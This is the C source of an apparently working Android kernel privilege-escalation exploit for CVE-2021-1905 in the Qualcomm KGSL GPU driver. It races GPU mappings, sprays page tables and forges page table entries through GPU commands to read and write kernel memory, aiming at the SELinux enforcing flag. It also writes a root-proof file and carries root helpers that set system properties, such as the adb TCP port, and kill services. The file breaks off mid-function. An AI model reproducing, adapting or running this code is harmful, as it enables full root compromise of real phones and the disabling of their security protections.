/* kgsl-forge.c — CVE-2021-1905: forge a user PTE via the orphan GPU mapping.
 *
 * Chain: race -> orphan PTE into freed pages; pool-bypass so E's pages go to
 * buddy; spray 512x1MiB anon regions so E's pages become L2 PTE pages;
 * telescope-find one; forge entry j=8 to self-alias (region finder);
 * then forge it to selinux_enforcing and read/write kernel phys.
 *
 * PLATFORM — verified from loot/kernel.elf (embedded config + disasm), NOT assumed:
 *   "# CONFIG_ARM_LPAE is not set" -> 2-level short descriptors, 4-byte ptes.
 *   One 4KB PTE page holds 512 Linux ptes at +0x000..+0x7FF and the matching 512
 *   h/w descriptors at +0x800..+0xFFF (PTE_HWTABLE_OFF).  That is why every forge
 *   writes the sw half at ent*4 and the hw half at 0x800+ent*4.
 *
 * PTE encoding (Linux pte; live entry low12 = 0x75f):
 *   VALID(0)|YOUNG(1)|MT_WRITEALLOC(2..5=0111)|DIRTY(6)|USER(8)|XN(9)|SHARED(10)
 *   0x7df = the same with L_PTE_RDONLY (bit 7) set.  Clone attrs verbatim.
 *   Only bits 0..11 exist: this kernel has NO pte_special.  v3.18
 *   arch/arm/include/asm/pgtable-2level.h says verbatim:
 *       #define pte_special(pte)      (0)
 *       static inline pte_t pte_mkspecial(pte_t pte) { return pte; }
 *   and vm_normal_page here has no special branch (confirmed by disassembly).
 *   Do NOT "fix" teardown by setting bit 56/57/58 -- those are LPAE-only and do
 *   not exist in a 32-bit short descriptor.
 *
 *   The only lever left to keep zap_pte_range from page_remove_rmap()-ing (and
 *   __tlb_remove_page()-freeing) a forged kernel page is the VMA-flags branch:
 *   the VMA owning an armed entry must be VM_PFNMAP and NOT a COW mapping, i.e.
 *   (vm_flags & (VM_SHARED|VM_MAYWRITE)) != VM_MAYWRITE -> vm_normal_page==NULL.
 *   Otherwise always disarm before any teardown.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <dirent.h>
#include <sys/un.h>
#include <sys/socket.h>
#include <sys/reboot.h>
#include <unistd.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <signal.h>
#include <setjmp.h>
#include <sched.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <time.h>

/* Evict the (clean) L1 copy of the PTE page before an mprotect round-trip so the
   kernel's software PTE read hits L2 and sees the fresh GPU re-forge. */
static unsigned char g_scratch[8*1024*1024];
static void thrash(void){ volatile unsigned char *p=g_scratch;
    for(size_t i=0;i<sizeof(g_scratch);i+=64) p[i]=(unsigned char)(i>>6); }
#define KGSL_IOC_TYPE 0x09
#define DEV "/dev/kgsl-3d0"
#define USE_CPU_MAP 0x10000000ULL
#define ESIZE 0x200000ULL
#define XP 0xb0000000UL
#define XC 0xb0400000UL
#define PRE 0xb2000000UL
#define RBASE 0x50000000UL
#define RSTRIDE 0x200000UL
#define NR 256
#define NSIG 24
static unsigned char sigbits[NR][64];
#define ATTRS 0x75f
/* a valid user sw pte low12: 0x75f=writable, 0x7df=read-only (L_PTE_RDONLY bit7) */
#define ISPTE(x) (((x)&0xFFFu)==0x75fu || ((x)&0xFFFu)==0x7dfu)
#define SELINUX_PHYS 0x41561000u     /* 0xc1561c7c - 0xc0000000 + 0x40000000 */
#define SELINUX_OFF  0xc7cu
struct kgsl_gpumem_alloc_id { unsigned int id, flags; size_t size, mmapsize; unsigned long gpuaddr; unsigned long __pad[2]; };
struct kgsl_gpuobj_alloc { uint64_t size, flags, va_len, mmapsize; unsigned int id, metadata_len; uint64_t metadata; };
struct kgsl_gpuobj_info  { uint64_t gpuaddr, flags, size, va_len, va_addr; unsigned int id; };
struct kgsl_gpuobj_free  { uint64_t flags, priv; unsigned int id, type, len; };
struct kgsl_drawctxt_create { unsigned int flags, drawctxt_id; };
struct kgsl_drawctxt_destroy { unsigned int drawctxt_id; };
struct kgsl_command_object { uint64_t offset, gpuaddr, size; unsigned int flags, id; };
struct kgsl_gpu_command { uint64_t flags; uint64_t cmdlist; unsigned int cmdsize, numcmds;
    uint64_t objlist; unsigned int objsize, numobjs; uint64_t synclist; unsigned int syncsize, numsyncs, context_id, timestamp; };
#define IOCTL_CTXT_CREATE   _IOWR(KGSL_IOC_TYPE,0x13,struct kgsl_drawctxt_create)
struct kgsl_device_waittimestamp_ctxtid { unsigned int context_id, timestamp, timeout; };
#define IOCTL_DEVICE_WAITTIMESTAMP_CTXTID _IOW(KGSL_IOC_TYPE,0x7,struct kgsl_device_waittimestamp_ctxtid)
#define IOCTL_CTXT_DESTROY  _IOW (KGSL_IOC_TYPE,0x14,struct kgsl_drawctxt_destroy)
#define IOCTL_PMEM_ALLOC_ID _IOWR(KGSL_IOC_TYPE,0x34,struct kgsl_gpumem_alloc_id)
#define IOCTL_GPUOBJ_ALLOC  _IOWR(KGSL_IOC_TYPE,0x45,struct kgsl_gpuobj_alloc)
#define IOCTL_GPUOBJ_FREE   _IOWR(KGSL_IOC_TYPE,0x46,struct kgsl_gpuobj_free)
#define IOCTL_GPUOBJ_INFO   _IOWR(KGSL_IOC_TYPE,0x47,struct kgsl_gpuobj_info)
#define IOCTL_GPU_COMMAND   _IOWR(KGSL_IOC_TYPE,0x4A,struct kgsl_gpu_command)
#define KGSL_CONTEXT_PREAMBLE 0x10
#define KGSL_CONTEXT_NO_GMEM_ALLOC 0x2
#define KGSL_CMDBATCH_MEMLIST 0x1
#define KGSL_CMDLIST_IB 0x1
#define KGSL_OBJLIST_MEMOBJ 0x8
#define CP_MEM_WRITE 0x3d
#define CP_MEM_TO_MEM 0x73
static int fd; static uint32_t *cmd,*mark; static uint64_t cgpu,mgpu; static unsigned cid,ctx;
static volatile int g_to=0;
static void on_alarm(int s){ (void)s; write(1,"[!] term/alarm (keeper holds fd, no teardown)\n",46); _exit(0x42); }

/* Idle forever using ONLY syscalls Termux's seccomp filter allows.
   pause() is NOT one of them: a park built on pause() dies with SIGSYS
   ("Bad system call") -- which is why the parked process kept vanishing, and a
   SIGSYS kill while forged PTEs are armed is exactly the zap_pte_range panic.
   nanosleep() is allowed (the shell's own `sleep` uses it), and an ignored
   signal cannot interrupt it. */
static void park_idle(void){ struct timespec ts; ts.tv_sec=60; ts.tv_nsec=0;
    for(;;) nanosleep(&ts,NULL); }
static unsigned int parity(unsigned int v){ v^=v>>16; v^=v>>8; v^=v>>4; v&=0xf; return (0x9669u>>v)&1; }
static unsigned int t7(unsigned int op,unsigned int cnt){ cnt&=0x3fff;op&=0x7f; return (7u<<28)|cnt|(parity(cnt)<<15)|(op<<16)|(parity(op)<<23); }
static unsigned int *put_addr(unsigned int *p,uint64_t a){ *p++=(unsigned)a; *p++=(unsigned)(a>>32); return p; }
static uint32_t submit(unsigned cdwords,uint32_t mval){
    struct kgsl_command_object cob; memset(&cob,0,sizeof cob);
    cob.gpuaddr=cgpu; cob.size=(uint64_t)cdwords*4; cob.flags=KGSL_CMDLIST_IB;
    struct kgsl_command_object mo; memset(&mo,0,sizeof mo);
    mo.gpuaddr=cgpu; mo.size=0x10000; mo.flags=KGSL_OBJLIST_MEMOBJ; mo.id=cid;
    struct kgsl_gpu_command gc; memset(&gc,0,sizeof gc);
    gc.flags=KGSL_CMDBATCH_MEMLIST; gc.context_id=ctx;
    gc.cmdlist=(uint64_t)(uintptr_t)&cob; gc.cmdsize=sizeof cob; gc.numcmds=1;
    gc.objlist=(uint64_t)(uintptr_t)&mo; gc.objsize=sizeof mo; gc.numobjs=1;
    int rc=ioctl(fd,IOCTL_GPU_COMMAND,&gc);
    uint32_t ts=gc.timestamp;
    if(rc<0){ printf("[!] gpu_command rc=%d errno=%d (dispatcher gone -> parking)\n",rc,errno); for(;;) park_idle(); }
    /* Q1/Q4: retire-gate on the GPU timestamp register (coherent) instead of the
       cacheable marker.  -EPROTO=fault fired, -ETIMEDOUT=inflight stuck/recovering.
       Never pile another submit into an in-progress recovery: park instead. */
    struct kgsl_device_waittimestamp_ctxtid w={ctx, ts, 1500};
    int wr=ioctl(fd,IOCTL_DEVICE_WAITTIMESTAMP_CTXTID,&w);
    if(wr<0){ printf("[!] waitts ts=%u rc=%d errno=%d -> parking (keeper holds fd)\n",ts,wr,errno); for(;;) park_idle(); }
    (void)cdwords; (void)mval;
    return ts;
}
#define CP_EVENT_WRITE 0x46
static uint32_t gw32(uint64_t gaddr,uint32_t val,uint32_t mval){
    mark[0]=0; uint32_t *p=cmd; memset(cmd,0,0x1000);
    *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,gaddr); *p++=val;
    /* CACHE_FLUSH_TS: force the GPU to write back its dirty cache to L2/DRAM */
    *p++=t7(CP_EVENT_WRITE,4); *p++=0x1Cu; p=put_addr(p,mgpu); *p++=0u;
    *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,mgpu);  *p++=mval;
    return submit((unsigned)(p-cmd),mval);
}
static void *svmmap(unsigned id,size_t len,void *hint,int fixed){
    int fl=MAP_SHARED|(fixed?MAP_FIXED:0);
    return mmap(hint,len,PROT_READ|PROT_WRITE,fl,fd,(off_t)id<<12);
}
static sigjmp_buf jb; static volatile int faulted; static volatile int g_sig,g_code;
static void segv(int s, siginfo_t *si, void *ctx){ (void)ctx; g_sig=s; g_code=si?si->si_code:0; faulted=1; siglongjmp(jb,1); }
static uint32_t guarded_rd(unsigned long va){
    faulted=0;
    if(sigsetjmp(jb,1)==0){ uint32_t v=*(volatile uint32_t*)va; return faulted?0xFFFFFFFFu:v; }
    return 0xFFFFFFFFu;
}
static int gwr(unsigned long va, uint32_t val, const char*tag){
    faulted=0; g_sig=0; g_code=0;
    if(sigsetjmp(jb,1)==0){ *(volatile uint32_t*)va=val; printf("[W] %s OK val=0x%08x\n",tag,val); return 0; }
    printf("[W] %s FAULT sig=%d si_code=%d\n",tag,g_sig,g_code); return -1;
}
static int guarded_wr(unsigned long va, uint32_t val){
    faulted=0;
    if(sigsetjmp(jb,1)==0){ *(volatile uint32_t*)va=val; return faulted?-1:0; }
    return -1;
}
static uint32_t gw_forge(uint64_t base,uint32_t ent,uint32_t va,uint32_t mval){
    mark[0]=0; uint32_t *p=cmd; memset(cmd,0,0x1000);
    uint32_t pa=(va-0xc0000000u+0x40000000u)&0xFFFFF000u;
    /* Final design: hw = pa|0x57f (AP[2:0]=011 = user-RW) forged DIRECTLY,
       so the store never faults -> no ptl/mmap_sem/TLB-shootdown, no kernel involvement
       at all.  This is the configuration that landed the real_cred store and the
       earlier static writes.  sw = pa|0x71f (clean, writable, present) is the armed
       safety net: if a store ever faults (stale walk), it is a write fault on a clean
       writable pte -> the (verified-intact) heal fires, or at worst a catchable SIGSEGV
       (the VMA stays PROT_READ).  NOTE: no mprotect(RW) at endgame -- it would regenerate
       hw from the clean sw to 111 (RO) and reintroduce the mandatory fault. */
    /* hw: AP=011 user-RW.  +0x800 = PTE_EXT_NG (bit11): set_pte_at ALWAYS sets nG for
       user ptes; without it the TLB entry is GLOBAL and matches every ASID -> a
       cross-process landmine onto kernel pages. */
    uint32_t sw=pa|0x71fu, hw=pa|0xd7fu;
    *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,base+(uint64_t)ent*4u);        *p++=sw;
    *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,base+0x800u+(uint64_t)ent*4u); *p++=hw;
    *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,mgpu); *p++=mval;
    return submit((unsigned)(p-cmd),mval);
}
#define SETTLE() thrash()
static void tel_page(uint64_t gpage, uint64_t dstgpu, uint32_t mval){
    mark[0]=0; uint32_t *p=cmd; memset(cmd,0,0x10000);
    for(int k=0;k<512;k++){ *p++=t7(CP_MEM_TO_MEM,9); *p++=0x20000004u;
        p=put_addr(p,dstgpu+(uint64_t)k*8u); p=put_addr(p,gpage+(uint64_t)k*8u);
        p=put_addr(p,gpage+(uint64_t)k*8u); p=put_addr(p,gpage+(uint64_t)k*8u); }
    *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,mgpu); *p++=mval;
    submit((unsigned)(p-cmd),mval);
}
/* Park instead of exiting.  Exiting tears down our GPU mappings -> kgsl_release
   -> the driver wedge (the "one good run per boot" cost).  Parking keeps the fd
   alive so no teardown ever happens, which also means a *failed* run does not
   wedge the driver.  Must defeat the 850s watchdog: on_alarm() _exit()s, which
   would tear down and wedge -- so SIGALRM is ignored here. */
static void park_forever(const char *why){
    printf("[-] %s; parking (holds fd -> no kgsl wedge)\n", why);
    fflush(0);
    signal(SIGALRM,SIG_IGN); signal(SIGTERM,SIG_IGN); signal(SIGINT,SIG_IGN);
    signal(SIGHUP,SIG_IGN);  signal(SIGPIPE,SIG_IGN);
    printf("[PARK] signals ignored; idling via nanosleep\n"); fflush(0);
    park_idle();
}
static void mk(const char*s){ ssize_t r=write(1,s,strlen(s)); (void)r; }
/* Zero a forged entry (sw+hw) so the mm-teardown zap skips it (pte_none). */
static void gw_zero(uint64_t base,uint32_t ent){
    mark[0]=0; uint32_t *p=cmd; memset(cmd,0,0x1000);
    *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,base+(uint64_t)ent*4u);        *p++=0u;
    *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,base+0x800u+(uint64_t)ent*4u); *p++=0u;
    *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,mgpu); *p++=0x7f0u;
    submit((unsigned)(p-cmd),0x7f0u);
}
/* Every slot this program ever forges.  INVARIANT: all of them must be cleared
   before fork()/park.  A slot that survives teardown is vm_normal_page()d ->
   page_remove_rmap() -> __tlb_remove_page(), i.e. the kernel page is freed into
   the buddy allocator (delayed corruption -> the stochastic panic).  fork() is
   the worst case: copy_one_pte runs get_page/page_dup_rmap on present ptes and
   the child's execve teardown then zaps them.  Slot 7 is the self-alias window
   and must be cleared LAST (it is the mapping we clear through). */
static const uint32_t FORGED_SLOTS[]={4,5,6,231,236,248,7};
#define NFORGED ((int)(sizeof FORGED_SLOTS/sizeof FORGED_SLOTS[0]))
static void gw_zero_all(uint64_t gpage){
    for(int i=0;i<NFORGED;i++) gw_zero(gpage,FORGED_SLOTS[i]);
}
/* Read-only diagnostic: /proc/self/smaps VmFlags for our spray range and for any
   driver (kgsl) mapping.  This settles whether the armed VMA is VM_PFNMAP and not
   a COW mapping -- the real non-LPAE lever: VM_PFNMAP && !COW makes
   vm_normal_page() return NULL, so zap_pte_range() never rmap/frees a forged
   kernel page (there is no pte_special bit on this kernel).  Harmless: no syscall
   that changes mappings. */
static void dump_vmflags(void){
    FILE *f=fopen("/proc/self/smaps","r");
    if(!f){ printf("[3v] smaps: %s\n",strerror(errno)); return; }
    char *ln=NULL,*hdr=NULL; size_t cap=0; int shown=0;
    while(getline(&ln,&cap,f)>0){
        if(ln[0]>='0'&&ln[0]<='9'){
            free(hdr); hdr=strdup(ln);
            if(hdr){ char *p=strchr(hdr,'\n'); if(p)*p=0; }
        } else if(!strncmp(ln,"VmFlags:",8) && hdr && shown<24){
            unsigned long a=0,b=0;
            if(sscanf(hdr,"%lx-%lx",&a,&b)==2){
                int hit=(a>=RBASE && a<RBASE+(unsigned long)NR*RSTRIDE) || strstr(hdr,"kgsl");
                if(hit){ printf("[3v] %-46s | %s",hdr,ln); shown++; }
            }
        }
        if(shown>=24) break;
    }
    free(ln); free(hdr); fclose(f);
}
static void proof_root(void){
    int f=open("/data/data/com.termux/files/home/rootproof.txt",O_WRONLY|O_CREAT|O_TRUNC,0644);
    if(f>=0){ char b[160]; int n=snprintf(b,sizeof b,
        "uid=%d euid=%d gid=%d egid=%d\n",(int)getuid(),(int)geteuid(),(int)getgid(),(int)getegid());
        if(n>0){ ssize_t r=write(f,b,(size_t)n); (void)r; } close(f); }
    else printf("[!] proof open: %s\n",strerror(errno));
}
struct shared { volatile int go; volatile int done; volatile long vchild; volatile int errchild; };


/* ---- Android property write + process restart, as root, with NO exec ----
   setprop(1) ultimately sends a prop_msg on /dev/socket/property_service; we
   speak that protocol directly.  Restarting a service = kill its pid and let
   init respawn it (so it re-reads e.g. service.adb.tcp.port). */
static int prop_set(const char *name, const char *val){
    int fd=socket(AF_UNIX,SOCK_STREAM,0); if(fd<0) return -1;
    struct sockaddr_un sa; memset(&sa,0,sizeof sa); sa.sun_family=AF_UNIX;
    strncpy(sa.sun_path,"/dev/socket/property_service",sizeof sa.sun_path-1);
    if(connect(fd,(struct sockaddr*)&sa,sizeof sa)<0){ close(fd); return -1; }
    struct { unsigned cmd; char name[32]; char value[92]; } m;
    memset(&m,0,sizeof m); m.cmd=1u;
    strncpy(m.name,name,31); strncpy(m.value,val,91);
    ssize_t w=write(fd,&m,sizeof m);
    close(fd);
    return (w==(ssize_t)sizeof m)?0:-1;
}
static int prop_set2(const char *name, const char *val){
    int fd=socket(AF_UNIX,SOCK_STREAM,0); if(fd<0) return -1;
    struct sockaddr_un sa; memset(&sa,0,sizeof sa); sa.sun_family=AF_UNIX;
    strncpy(sa.sun_path,"/dev/socket/property_service",sizeof sa.sun_path-1);
    if(connect(fd,(struct sockaddr*)&sa,sizeof sa)<0){ close(fd); return -1; }
    uint32_t u; ssize_t z;
    u=0x00020001u; z=write(fd,&u,4); (void)z;
    u=(uint32_t)strlen(name); z=write(fd,&u,4); z=write(fd,name,(size_t)u); (void)z;
    u=(uint32_t)strlen(val);  z=write(fd,&u,4); z=write(fd,val,(size_t)u);  (void)z;
    uint32_t rc=0xffffffffu; z=read(fd,&rc,4); (void)z; close(fd);
    return (int)rc;
}
static int restart_by_comm(const char *needle){
    DIR *d=opendir("/proc"); if(!d) return -1; struct dirent *e; int n=0;
    while((e=readdir(d))){
        if(e->d_name[0]<'0'||e->d_name[0]>'9') continue;
        char p[64]; snprintf(p,64,"/proc/%s/comm",e->d_name);
        int f=open(p,O_RDONLY); if(f<0) continue;
        char b[32]; memset(b,0,sizeof b); int r=read(f,b,31); close(f);
        if(r>0 && strstr(b,needle)){ int pid=atoi(e->d_name); if(kill(pid,SIGTERM)==0) n++; }
    }
    closedir(d);
    return n;
}

static void gw_window(uint64_t gpage, uint32_t B, uint32_t attr, uint32_t hi,
                      int zero, uint32_t mval){
    mark[0]=0; uint32_t *p=cmd; memset(cmd,0,0x10000);
    for(int e=0;e<512;e++){
        uint32_t lo, hv;
        if(zero){ lo=0; hv=0; }
        else { lo=(uint32_t)((B+(uint32_t)e*0x1000u)&0xFFFFF000u)|attr; hv=hi; }
        *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,gpage+(uint64_t)e*8u); *p++=lo;
        *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,gpage+(uint64_t)e*8u+4u); *p++=hv;
    }
    *p++=t7(CP_EVENT_WRITE,4); *p++=0x1Cu; p=put_addr(p,mgpu); *p++=0u;
    *p++=t7(CP_MEM_WRITE,3); p=put_addr(p,mgpu); *p++=mval;
    submit((unsigned)(p-cmd),mval);
}
int main(void){
    setvbuf(stdout,NULL,_IONBF,0);
    /* NOTE: do NOT pin to one cpu before the race.  The CVE is triggered by two
       CONCURRENT svmmap calls; pinning the parent (and the child it forks) to cpu0
       serialises them and the race produces no mapping at all (observed:
       tracked=0x0).  The pin that matters for PTE coherency happens at [0a], after
       the race and before the pool pre-fill / spray / forge. */

    struct sigaction sact; memset(&sact,0,sizeof sact); sact.sa_sigaction=segv; sact.sa_flags=SA_SIGINFO;
    sigaction(SIGSEGV,&sact,NULL); sigaction(SIGBUS,&sact,NULL);
    signal(SIGALRM,on_alarm); alarm(850);
    setvbuf(stdout,NULL,_IONBF,0);   /* unbuffered: survive the exit-teardown hang */
    printf("== kgsl FORGE -> kernel phys (uid=%d) ==\n",(int)getuid());
    fd=open(DEV,O_RDWR); if(fd<0){ printf("[-] open: %s\n",strerror(errno)); return 1; }
    /* Q3: permanent reference holder.  kgsl_release (30s uninterruptible detach +
       BUG_ON(active_cnt) under device->mutex) runs only when the LAST fd ref drops;
       keeping one forever means it never runs, so the driver never wedges.
       Parent's exit drops refcount 2->1 only. */
    { pid_t k=fork();
      if(k==0){ setsid(); alarm(0);
                signal(SIGALRM,SIG_IGN); signal(SIGTERM,SIG_IGN); signal(SIGINT,SIG_IGN);
                signal(SIGHUP,SIG_IGN); signal(SIGPIPE,SIG_IGN);
                signal(SIGSEGV,SIG_DFL); signal(SIGBUS,SIG_DFL);
                for(;;) park_idle(); } }

    struct kgsl_gpumem_alloc_id a; memset(&a,0,sizeof a); a.size=0x10000;
    ioctl(fd,IOCTL_PMEM_ALLOC_ID,&a); cid=a.id; cgpu=a.gpuaddr;
    cmd=mmap(NULL,0x10000,PROT_READ|PROT_WRITE,MAP_SHARED,fd,(off_t)cid<<12); memset(cmd,0,0x10000);
    memset(&a,0,sizeof a); a.size=0x1000; ioctl(fd,IOCTL_PMEM_ALLOC_ID,&a); mgpu=a.gpuaddr;
    mark=mmap(NULL,0x1000,PROT_READ|PROT_WRITE,MAP_SHARED,fd,(off_t)a.id<<12); mark[0]=0;
    struct kgsl_drawctxt_create cc; memset(&cc,0,sizeof cc);
    cc.flags=KGSL_CONTEXT_PREAMBLE|KGSL_CONTEXT_NO_GMEM_ALLOC;   /* keep PREAMBLE: our IB is raw */
    ioctl(fd,IOCTL_CTXT_CREATE,&cc); ctx=cc.drawctxt_id;

    /* scratch for telescope reads */
    struct kgsl_gpuobj_alloc sc; memset(&sc,0,sizeof sc);
    sc.size=0x1000; sc.flags=USE_CPU_MAP; sc.va_len=0x1000;
    ioctl(fd,IOCTL_GPUOBJ_ALLOC,&sc);
    uint64_t *scratch=svmmap(sc.id,0x1000,NULL,0);
    uint64_t scg=(uint64_t)(uintptr_t)scratch;
    if(scratch==MAP_FAILED){ printf("[-] scratch\n"); return 1; }
    memset(scratch,0,0x1000);

    struct kgsl_gpuobj_alloc sa; memset(&sa,0,sizeof sa);
    sa.size=ESIZE; sa.flags=USE_CPU_MAP; sa.va_len=ESIZE;
    if(ioctl(fd,IOCTL_GPUOBJ_ALLOC,&sa)<0){ printf("[-] alloc: %s\n",strerror(errno)); return 1; }
    unsigned id=sa.id;
    void *v1=svmmap(id,ESIZE,NULL,0);
    void *m=mremap(v1,ESIZE,0x1000,0); if(m!=MAP_FAILED) v1=m;
    svmmap(id,ESIZE,(void*)PRE,1);

    struct shared *sh=mmap(NULL,sizeof(*sh),PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
    sh->go=0; sh->done=0; sh->vchild=-1; sh->errchild=0;
    pid_t pid=fork();
    if(pid==0){ __sync_fetch_and_add(&sh->go,1); while(sh->go<2) sched_yield();
        void *v=svmmap(id,ESIZE,(void*)XC,1);
        sh->vchild=(long)v; sh->errchild=errno; sh->done=1; _exit(0); }
    __sync_fetch_and_add(&sh->go,1); while(sh->go<2) sched_yield();
    void *vp=svmmap(id,ESIZE,(void*)XP,1); (void)vp;
    for(int i=0;i<400000 && !sh->done;i++) sched_yield();
    waitpid(pid,NULL,0);
    struct kgsl_gpuobj_info si; memset(&si,0,sizeof si); si.id=id; ioctl(fd,IOCTL_GPUOBJ_INFO,&si);
    uint64_t Gorph=(si.gpuaddr==XP)?XC:XP;
    printf("[1] orphan=0x%llx (tracked=0x%llx)\n",(unsigned long long)Gorph,(unsigned long long)si.gpuaddr);
    if(Gorph==0){ printf("[-] race failed (no mapping); ABORT before free\n"); return 1; }

    /* PRE-FREE verify: GPU-write magic to orphan page0, read back via v1 (E page0 CPU map) */
    gw32(Gorph, 0xCAFED00D, 0x50);
    uint32_t vv=*(volatile uint32_t*)v1;
    printf("[1v] orphan page0 magic via v1 = 0x%08x %s\n", vv, vv==0xCAFED00D?"OK":"MISMATCH");
    if(vv!=0xCAFED00D) park_forever("orphan not E page0 (pre-free)");
    if (getenv("STOP_AFTER_1V")) { printf("[TEST] stop-after-1v\n"); fflush(stdout); _exit(0); }

    /* Pin to one CPU AFTER the race: free + pre-fill + spray must share one PCP list */
    { cpu_set_t cs; CPU_ZERO(&cs); CPU_SET(0,&cs); int sr=sched_setaffinity(0,sizeof cs,&cs);
      printf("[0a] sched_setaffinity rc=%d errno=%d\n", sr, errno); }

    /* pool bypass immediately before free.  Cheap & idempotent: alloc->free only
       (the pool zeroes pages on entry; no CPU mmap/memset churn). */
    { enum { PB=72 }; static unsigned pbid[PB]; int pb=0;
      for(int i=0;i<PB;i++){ struct kgsl_gpuobj_alloc x; memset(&x,0,sizeof x);
        x.size=ESIZE; x.flags=USE_CPU_MAP; x.va_len=ESIZE;
        if(ioctl(fd,IOCTL_GPUOBJ_ALLOC,&x)<0) break;
        pbid[pb++]=x.id; }
      for(int i=0;i<pb;i++){ struct kgsl_gpuobj_free f; memset(&f,0,sizeof f); f.id=pbid[i];
        ioctl(fd,IOCTL_GPUOBJ_FREE,&f); }
      printf("[0] pool pre-filled %d pages\n",pb*512); }

    struct kgsl_gpuobj_free ff; memset(&ff,0,sizeof ff); ff.id=id;
    ioctl(fd,IOCTL_GPUOBJ_FREE,&ff);
    munmap(v1,0x1000); munmap((void*)XP,ESIZE); munmap((void*)XC,ESIZE);
    struct kgsl_gpuobj_info qi; memset(&qi,0,sizeof qi); qi.id=id;
    int qr=ioctl(fd,IOCTL_GPUOBJ_INFO,&qi);
    printf("[2] destroyed=%d\n",qr!=0);

    /* PTE spray */
    int nreg=0;
    for(int r=0;r<NR;r++){
        void *p=mmap((void*)(RBASE+(unsigned long)r*RSTRIDE),RSTRIDE,
                     PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS|MAP_FIXED,-1,0);
        if(p==MAP_FAILED) break;
        /* arm64 signature: region-unique sparse present set over 512 8-byte
           PTEs. Sets {(29r+53i) mod 512} are distinct for distinct r. */
        memset(sigbits[r],0,64);
        for(int i=0;i<NSIG;i++){ int q=(29*r+53*i)&511;
            ((volatile uint32_t*)p)[q*1024]=0xAB000000u+(unsigned)r*256u+(unsigned)q;
            sigbits[r][q>>3]|=(unsigned char)(1u<<(q&7)); }
        /* Regions stay PROT_READ -- this is the flow that reached uid 0.  The proof forges ONLY the sw half and restores it, so it
           needs no protection change; the endgame's per-entry WMAP is what raises
           a single page to RW, and that mprotect is a real change, so
           change_pte_range -> set_pte_at regenerates the hw descriptor from our
           forged sw entry and the CPU can then read the mapped page. */
        mprotect(p,RSTRIDE,PROT_READ);
        nreg++;
    }
    printf("[3] sprayed %d regions\n",nreg);
    dump_vmflags();

    /* self-test the fault handler BEFORE touching anything */
    printf("[3d] guarded self-test 0xdeadb000 -> 0x%08x (must return quickly)\n",
           guarded_rd(0xdeadb000UL));

    /* arm64 forge proof: find a signature-matched page table, then alias one
       present entry over another and read back. All VAs are our own region;
       every change is restored. */
    int best_pi=-1,best_r=-1; static uint32_t pg[1024];
    for(int pi=0;pi<512 && best_pi<0;pi++){
        tel_page(Gorph+(uint64_t)pi*0x1000u, scg, 0x800u+(uint32_t)pi);
        uint32_t *w=(uint32_t*)scratch; unsigned char obs[64]; memset(obs,0,64);
        int present=0;
        for(int e=0;e<512;e++){ uint32_t lo=w[e*2];
            if(lo!=0u && (lo&3u)==3u){ obs[e>>3]|=(unsigned char)(1u<<(e&7)); present++; } }
        if(present==NSIG){
            for(int r=0;r<nreg;r++) if(!memcmp(obs,sigbits[r],64)){
                best_pi=pi; best_r=r; memcpy(pg,w,4096); break; }
        }
        if((pi&63)==63){ printf("[4p] scanned %d\n",pi+1); fflush(0); }
    }
    if(best_pi<0) park_forever("no signature match");
    unsigned long rb=RBASE+(unsigned long)best_r*RSTRIDE;
    uint64_t gpage=Gorph+(uint64_t)best_pi*0x1000u;
    printf("[5] owner page=%d region=%d rb=0x%lx\n",best_pi,best_r,rb);
    int ea=-1,eb=-1;
    for(int e=0;e<512;e++){ if(pg[e*2] && (pg[e*2]&3u)==3u){
        if(ea<0) ea=e; else if(eb<0){ eb=e; break; } } }
    uint32_t alo=pg[ea*2],ahi=pg[ea*2+1],blo=pg[eb*2],bhi=pg[eb*2+1];
    printf("[5] ea=%d lo=%08x hi=%08x | eb=%d lo=%08x hi=%08x\n",ea,alo,ahi,eb,blo,bhi);
    uint32_t ma=*(volatile uint32_t*)(rb+(unsigned long)ea*0x1000);
    uint32_t mb=*(volatile uint32_t*)(rb+(unsigned long)eb*0x1000);
    printf("[5] magic_a=%08x magic_b=%08x\n",ma,mb);
    if(!getenv("ALIAS")) park_forever("recon-only (ALIAS=1 to forge)");
    mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ|PROT_WRITE);
    SETTLE();
    gw32(gpage+(uint64_t)eb*8u, alo, 0x900);
    gw32(gpage+(uint64_t)eb*8u+4u, ahi, 0x901);
    SETTLE();
    { tel_page(gpage, scg, 0x910); uint32_t *ww=(uint32_t*)scratch;
      printf("[5] readback eb lo=%08x hi=%08x (want lo=%08x hi=%08x)\n",
             ww[eb*2], ww[eb*2+1], alo, ahi); }
    mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ);
    uint32_t m2=*(volatile uint32_t*)(rb+(unsigned long)eb*0x1000);
    printf("[5] forged-b=%08x magic_a=%08x %s\n",m2,ma,m2==ma?"ALIAS-OK":"ALIAS-NO");
    mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ|PROT_WRITE);
    SETTLE();
    gw32(gpage+(uint64_t)eb*8u, blo, 0x902);
    gw32(gpage+(uint64_t)eb*8u+4u, bhi, 0x903);
    SETTLE();
    mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ);
    uint32_t m3=*(volatile uint32_t*)(rb+(unsigned long)eb*0x1000);
    printf("[5] restored-b=%08x magic_b=%08x %s\n",m3,mb,m3==mb?"RESTORED":"RESTORE-FAIL");
    { /* kernel read test: forge eb -> page of selinux_enforcing */
